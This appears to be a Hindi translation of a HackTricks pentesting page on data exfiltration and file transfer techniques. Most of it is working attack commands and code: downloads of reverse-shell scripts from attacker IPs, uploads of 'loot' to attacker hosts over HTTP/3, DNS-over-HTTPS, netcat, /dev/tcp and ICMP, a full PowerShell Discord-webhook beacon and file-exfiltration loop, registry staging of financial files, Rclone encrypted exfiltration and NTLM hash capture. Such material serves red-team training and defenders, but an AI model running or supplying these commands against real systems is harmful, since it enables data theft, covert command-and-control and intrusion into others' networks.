# <span class="translation-source-anchor" id="exfiltration"></span>डेटा निष्कासन

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
>  `C:\Users\Public` में डेटा तैयार करने और वैध बैकअप का रूप देने के लिए Rclone से उसे बाहर भेजने का शुरू से अंत तक उदाहरण देखने के लिए, नीचे दिया गया कार्यप्रवाह देखें।

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>जानकारी बाहर भेजने के लिए आम तौर पर श्वेतसूची में शामिल डोमेन

दुरुपयोग किए जा सकने वाले आम तौर पर श्वेतसूची में शामिल डोमेन खोजने के लिए [https://lots-project.com/](https://lots-project.com/) देखें

## <span class="translation-source-anchor" id="copypaste-base64"></span>कॉपी\&Base64 पेस्ट करें

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>फ़ाइलें अपलोड करें

- [**फाइल अपलोड वाले SimpleHttpServer**](https://gist.github.com/UniIsland/3346170)
- [**GET और POST अनुरोध (साथ ही हेडर) प्रिंट करने वाला SimpleHttpServer**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python मॉड्यूल [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS सर्वर**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

यदि एग्रेस नियंत्रणों को पारंपरिक **TCP/443** निरीक्षण के लिए समायोजित किया गया है, लेकिन **UDP/443** के मामले में वे ढीले हैं, तो **HTTP/3** को बाध्य करके स्थानांतरण को TLS-over-TCP के बजाय **QUIC** पर भेजा जा सकता है। हमलावर के एंडपॉइंट को नेटिव HTTP/3 समर्थन की आवश्यकता होती है (उदाहरण के लिए, ऐसा रिवर्स प्रॉक्सी या अपलोड एंडपॉइंट जो पहले से `Alt-Svc: h3` का विज्ञापन कर रहा हो)।

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

2025 के एक शोधपत्र (QUIC-Exfil) में पाया गया कि QUIC के एन्क्रिप्ट किए गए हेडर और गतिशील पते में बदलाव के कारण, TLS- या DNS-आधारित चैनलों की तुलना में फ़ायरवॉल स्तर पर डेटा निष्कासन का पता लगाना कठिन हो सकता है, और इसमें सर्वर-पसंदीदा-पते वाली एक विधि प्रदर्शित की गई, जो डेटा निष्कासन को सर्वर-साइड कनेक्शन माइग्रेशन का रूप देती है।<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>पहले से हस्ताक्षरित / प्रत्यायोजित ऑब्जेक्ट-स्टोरेज अपलोड

जब आप कम अवधि वाला **हस्ताक्षरित URL** बना सकते हैं या प्राप्त कर सकते हैं, तो पीड़ित को केवल एक सामान्य HTTPS क्लाइंट की आवश्यकता होती है। इससे होस्ट पर क्लाउड SDK या लंबे समय तक चलने वाले क्रेडेंशियल इंस्टॉल करने की ज़रूरत नहीं पड़ती।<sup>[[8]](#references)</sup> इससे आम ऑब्जेक्ट-स्टोरेज ट्रैफ़िक में घुलना-मिलना भी संभव होता है।

**Linux / macOS (AWS S3 पहले से हस्ताक्षरित `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 पहले से हस्ताक्षरित `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob के लिए SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- प्री-साइन किए गए URL / SAS टोकन आम तौर पर **पथ**, **HTTP विधि** और **समाप्ति** का दायरा तय करते हैं।<sup>[[8]](#references)[[10]](#references)</sup>
- Azure Blob `Put Blob` के लिए, `x-ms-blob-type: BlockBlob` अनिवार्य है।<sup>[[10]](#references)</sup>
- यह तरीका `curl`, `Invoke-WebRequest` या किसी भी ऐसे कस्टम इम्प्लांट के साथ अच्छी तरह काम करता है, जो कच्चा HTTPS `PUT` अनुरोध भेज सकता है।

### goshs

[goshs](https://github.com/patrickhener/goshs), `python3 -m http.server` का एकल-बाइनरी विकल्प है।<sup>[[4]](#references)</sup>
यह अपलोड, डाउनलोड, WebDAV, SFTP, SMB, TLS, प्रमाणीकरण, शेयर लिंक और OOB सहयोग सुविधाओं (DNS, SMTP, NTLM हैश कैप्चर) का समर्थन करता है।<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>C2 और डेटा निष्कासन के लिए वेबहुक (Discord/Slack/Teams)

वेबहुक केवल-लिखने वाले HTTPS एंडपॉइंट होते हैं, जो JSON और वैकल्पिक फ़ाइल हिस्से स्वीकार करते हैं। इन्हें आम तौर पर विश्वसनीय SaaS डोमेन के लिए अनुमति मिली होती है और OAuth/API कुंजियों की आवश्यकता नहीं होती, इसलिए ये आसानी से बीकनिंग और डेटा निष्कासन के लिए उपयोगी हैं।<sup>[[5]](#references)[[6]](#references)</sup>

मुख्य विचार:
- एंडपॉइंट: Discord में https://discord.com/api/webhooks/<id>/<token> का उपयोग होता है
- ऐसे POST multipart/form-data अनुरोध भेजें, जिसमें payload_json नाम का एक भाग हो और उसमें {"content":"..."} हो; साथ ही file नाम वाले वैकल्पिक फ़ाइल भाग भी हो सकते हैं।
- ऑपरेटर लूप का पैटर्न: आवधिक बीकन -> डायरेक्टरी टोही -> लक्षित फ़ाइल निष्कासन -> टोही डंप -> प्रतीक्षा। HTTP 204 NoContent/200 OK डिलीवरी की पुष्टि करते हैं।

PowerShell अवधारणा का प्रमाण (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- इसी तरह के तरीके अन्य सहयोग प्लेटफ़ॉर्म (Slack/Teams) पर भी लागू होते हैं; उनके इनकमिंग वेबहुक का उपयोग करें और URL तथा JSON स्कीमा को तदनुसार समायोजित करें।
- Discord Desktop कैश आर्टिफैक्ट और वेबहुक/API रिकवरी की DFIR जाँच के लिए, नीचे दिया गया संबंधित पृष्ठ देखें।<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Telegram Bot API फ़ाइल अपलोड

स्टेज की गई फ़ाइलों को आर्काइव करके, Bot API की `sendDocument` विधि के माध्यम से HTTPS पर Telegram चैट में भेजा जा सकता है। उल्लिखित मामले में, इस चैनल का उपयोग आर्काइव निष्कासन के लिए किया गया था।<sup>[[16]](#references)[[17]](#references)</sup>

भेजने वाले को एक वैध बॉट टोकन और एक ऐसा गंतव्य चैट चाहिए जहाँ बॉट पोस्ट कर सके। चैट को `chat_id` के रूप में और स्थानीय आर्काइव को multipart/form-data के `document` फ़ील्ड के रूप में दें। होस्ट किया गया API फ़िलहाल दस्तावेज़ों को 50 MB तक सीमित करता है; सफलता और API त्रुटि में अंतर करने के लिए JSON के `ok` फ़ील्ड की जाँच करें।<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>वापसी चैनल के रूप में रजिस्ट्री आर्टिफ़ैक्ट

जब कोड पहले से किसी बिल्ड या दस्तावेज़ीकरण वर्कर में चल रहा हो और पैकेज रजिस्ट्री से प्रमाणित हो सकता हो, तो रजिस्ट्री स्वयं एक वापसी चैनल बन सकती है। GemStuffer के उदाहरणों में, एक पेलोड ने प्राप्त प्रतिक्रिया फ़ाइलों के साथ **एक नया gem** बनाया और उसे RubyGems के `/api/v1/gems` के ज़रिए पुश करने का प्रयास किया; दूसरे ने प्राप्त प्रतिक्रिया को `README.md` में लिखा, उसका `.yardopts` लोडर हटाया, और **उसी gem का नया संस्करण** प्रकाशित करने का प्रयास किया। यह इंस्टॉलेशन के समय चलने वाले हुक से अलग है और इसके लिए एक मान्य प्रकाशन क्रेडेंशियल तथा बाहरी रजिस्ट्री तक पहुँच आवश्यक है।<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

दूसरे संस्करण में रजिस्ट्री के **वेबहुक कॉन्फ़िगरेशन को संग्रहण के रूप में इस्तेमाल किया गया**, न कि बाहरी कॉलबैक के रूप में। इसने zlib से एक रिस्पॉन्स को संपीड़ित किया, उसे URL-सुरक्षित Base64 में एनकोड किया, पैडिंग हटाई और उसे अधिकतम 220 वर्णों वाले क्रमांकित URL खंडों में बाँट दिया। वेबहुक प्रबंधित करने की अनुमति वाली कुंजी के साथ, `POST /api/v1/web_hooks` `gem_name` और `url` स्वीकार करता है; `GET /api/v1/web_hooks.json` उस खाते के लिए सहेजे गए URL की सूची देता है। क्रमांकित खंड और एक अंतिम मार्कर किसी अधिकृत पाठक को डेटा फिर से जोड़ने देते हैं। उदाहरण में `example.com` होस्ट, सहेजी गई वैल्यू में केवल एक प्लेसहोल्डर था; यह किसी काम कर रहे C2 एंडपॉइंट या सफल डिलीवरी का प्रमाण नहीं था।<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

शुरुआती [YARD `.yardopts` निष्पादन पथ](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) के लिए, रजिस्ट्री चैनल केवल निष्पादन के बाद की एक संभावना है। सफल `POST` या बाद में पढ़ा जा सकने वाला आर्टिफैक्ट अलग से देखा जाना चाहिए; उद्धृत नमूने मुख्यतः प्रकाशन और पंजीकरण के प्रयास दिखाते हैं।<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>स्टेजिंग और वापसी के लिए Windows Registry वैल्यू

Windows होस्ट पर कोड निष्पादन और HKLM कुंजी में लिखने की अनुमति होने पर, फ़ाइलों की सामग्री अलग फ़ाइलों के बजाय `REG_SZ` वैल्यू में स्टेज की जा सकती है। रिपोर्ट किए गए वर्कफ़्लो में, PowerShell ने एक्सटेंशन और आकार के आधार पर अधिकतम 40 फ़ाइलें चुनीं, उन्हें Base64 में एनकोड किया और हर फ़ाइल का मूल पथ तथा एनकोड की गई सामग्री, `HKLM:\SOFTWARE` के अंतर्गत एक क्रमांकित वैल्यू में रखी। इसने एक गणना वैल्यू भी लिखी। यह **स्थानीय स्टेजिंग** है, रजिस्ट्री द्वारा स्वयं डेटा बाहर भेजना नहीं; रिपोर्ट में अलग SMB कॉपियाँ और एक HTTP अपलोड बताया गया है।<sup>[[15]](#references)</sup>

इसी रिपोर्ट में बैकअप क्रेडेंशियल हासिल करने का एक अलग प्रयास भी बताया गया है, जो DCOM/CIM के ज़रिए चला और परिणाम लौटाने के लिए Remote Registry का इस्तेमाल करके `HKLM\SOFTWARE\VC31` से डेटा वापस लाया। इसका नतीजा अज्ञात था। नीचे दिया गया संक्षिप्त उदाहरण वित्तीय फ़ाइलों की स्टेजिंग का तरीका दिखाता है, न कि पहले बताए गए वापसी पथ को।<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

वैल्यू के नाम मनमाने होते हैं। इस तरीके में, एनकोड किए गए आकार की जाँच से **पहले** काउंटर बढ़ता है। रिपोर्ट की गई स्क्रिप्ट ने लिखने की त्रुटियों को भी दबा दिया। इसलिए `FINCOUNT` उन फ़ाइलों की संख्या दर्ज करता है जिन पर विचार किया गया, ज़रूरी नहीं कि लिखी गई वैल्यू की; जाँचें कि वास्तव में कौन-सी वैल्यू मौजूद हैं।<sup>[[15]](#references)</sup> अलग वापसी पथ के लिए, [Impacket WMI आउटपुट पुनर्प्राप्ति](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval) देखें।

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (क्लाउड/ऑब्जेक्ट-स्टोरेज के ज़रिए डेटा बाहर भेजना)

आधुनिक ऑपरेटर अक्सर **चुराए गए डेटा को स्थानीय रूप से स्टेज करते हैं** और फिर ट्रांसफ़र को सामान्य बैकअप या सिंक जॉब जैसा दिखाने के लिए [Rclone](https://rclone.org/) का इस्तेमाल करते हैं। एक व्यावहारिक तरीका है:

1. एक सामान्य रिमोट (`s3`, `webdav`, `drive`, `mega`, ...)
2. एक `crypt` रैपर, ताकि **सामग्री और फ़ाइलनाम क्लाइंट-साइड पर एन्क्रिप्ट हों**
3. एक वैकल्पिक `chunker` रैपर, यदि प्रदाता ऑब्जेक्ट के आकार की सीमा लागू करता हो या आप अपलोड की छोटी इकाइयाँ चाहते हों

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` फ़ाइलों की सामग्री और नाम, दोनों एन्क्रिप्ट कर सकता है।<sup>[[3]](#references)</sup>
- `chunker` बड़ी फ़ाइलों को पारदर्शी ढंग से विभाजित करता है और डाउनलोड के समय उन्हें फिर से जोड़ता है।<sup>[[11]](#references)</sup>
- `rclone.conf`, `crypt` सीक्रेट को **छिपाए हुए** रूप में रखता है; यह आराम की स्थिति में मज़बूत सुरक्षा नहीं है।<sup>[[3]](#references)</sup> कम समय के ऑपरेशनों के लिए, एक समर्पित अस्थायी कॉन्फ़िगरेशन का उपयोग करें और बाद में उसे हटा दें। यदि आपको इसे अधिक समय तक रखना ही पड़े, तो डिस्क पर बिना सुरक्षा वाली `rclone.conf` फ़ाइल छोड़ने के बजाय एन्क्रिप्टेड कॉन्फ़िगरेशन प्रबंधन (`RCLONE_CONFIG_PASS` / `--password-command`) को प्राथमिकता दें।<sup>[[11]](#references)</sup>
- यदि लक्ष्य पहले से **OneDrive**, **Google Drive** या **Dropbox** के साथ सिंक करता है, तो सिंक की गई डायरेक्टरी में डेटा की प्रतिलिपि डालने से नया ट्रांसफ़र बाइनरी डालने के बजाय पहले से स्वीकृत क्लाइंट का लाभ उठाया जा सकता है।

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP सर्वर (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP सर्वर (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP सर्वर (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** क्लाइंट

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

सर्वर के रूप में Kali

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

या **samba का उपयोग करके** SMB शेयर बनाएँ:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

विंडोज़

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) एक सिंगल-बाइनरी विकल्प है, जो SMB पर फ़ाइलें उपलब्ध कराता है और कनेक्ट होने वाले क्लाइंट से NTLM हैश कैप्चर करता है।<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

हमलावर के सिस्टम पर SSHd चल रहा होना चाहिए।

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

यदि पीड़ित के पास SSH है, तो हमलावर पीड़ित की डायरेक्टरी को अपने सिस्टम पर माउंट कर सकता है।

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>पीड़ित से फ़ाइल डाउनलोड करें

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>पीड़ित को फ़ाइल अपलोड करें

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

**@BinaryShadow\_** के सौजन्य से

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>HTTPS पर DNS (DoH)

यदि पारंपरिक UDP/53 DNS ट्रैफ़िक बहुत दिखाई देता है या ब्लॉक है, लेकिन बाहर जाने वाले HTTPS की व्यापक रूप से अनुमति है, तो सामान्य DNS-लेबल एक्सफ़िल्ट्रेशन पैटर्न को सार्वजनिक रिज़ॉल्वर को भेजे गए **DoH** अनुरोधों के भीतर लपेटा जा सकता है। प्रत्येक लेबल को 63-बाइट की DNS सीमा से काफ़ी नीचे रखें और Base32 जैसे DNS-सुरक्षित वर्णमाला का उपयोग करें।

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

`exf.attacker.tld` के लिए आधिकारिक DNS सर्वर पर, क्वेरीज़ को संख्यात्मक उपसर्ग के अनुसार क्रमबद्ध करें और Base32 स्ट्रीम को फिर से बनाएँ। इससे ट्रांसपोर्ट क्लासिक UDP/53 DNS के बजाय रिज़ॉल्वर तक HTTPS के भीतर रहता है।<sup>[[2]](#references)</sup>

पूर्ण द्विदिशीय DNS टनल टूलिंग (`iodine`, `dnscat2` आदि) के लिए, [टनलिंग पेज](tunneling-and-port-forwarding.md) देखें।

## **SMTP**

अगर आप किसी SMTP सर्वर को डेटा भेज सकते हैं, तो Python का उपयोग करके डेटा प्राप्त करने के लिए एक SMTP सर्वर बना सकते हैं:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) OOB एक्सफ़िल्ट्रेशन परिदृश्यों के दौरान ईमेल कॉलबैक प्राप्त करने के लिए तुरंत एक SMTP सर्वर शुरू कर सकता है।<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

प्राप्त ईमेल और कॉलबैक सीधे टर्मिनल आउटपुट में दिखाए जाते हैं।
पूर्ण OOB कवरेज के लिए इसे DNS कॉलबैक सर्वर के साथ जोड़ा जा सकता है:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

XP और 2003 में डिफ़ॉल्ट रूप से (अन्य में इसे इंस्टॉलेशन के दौरान स्पष्ट रूप से जोड़ना आवश्यक है)

Kali में, **TFTP सर्वर शुरू करें**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Python में TFTP सर्वर:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

**विक्टिम** पर, Kali सर्वर से कनेक्ट करें:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

PHP की एक-लाइनर से फ़ाइल डाउनलोड करें:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**पीड़ित**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
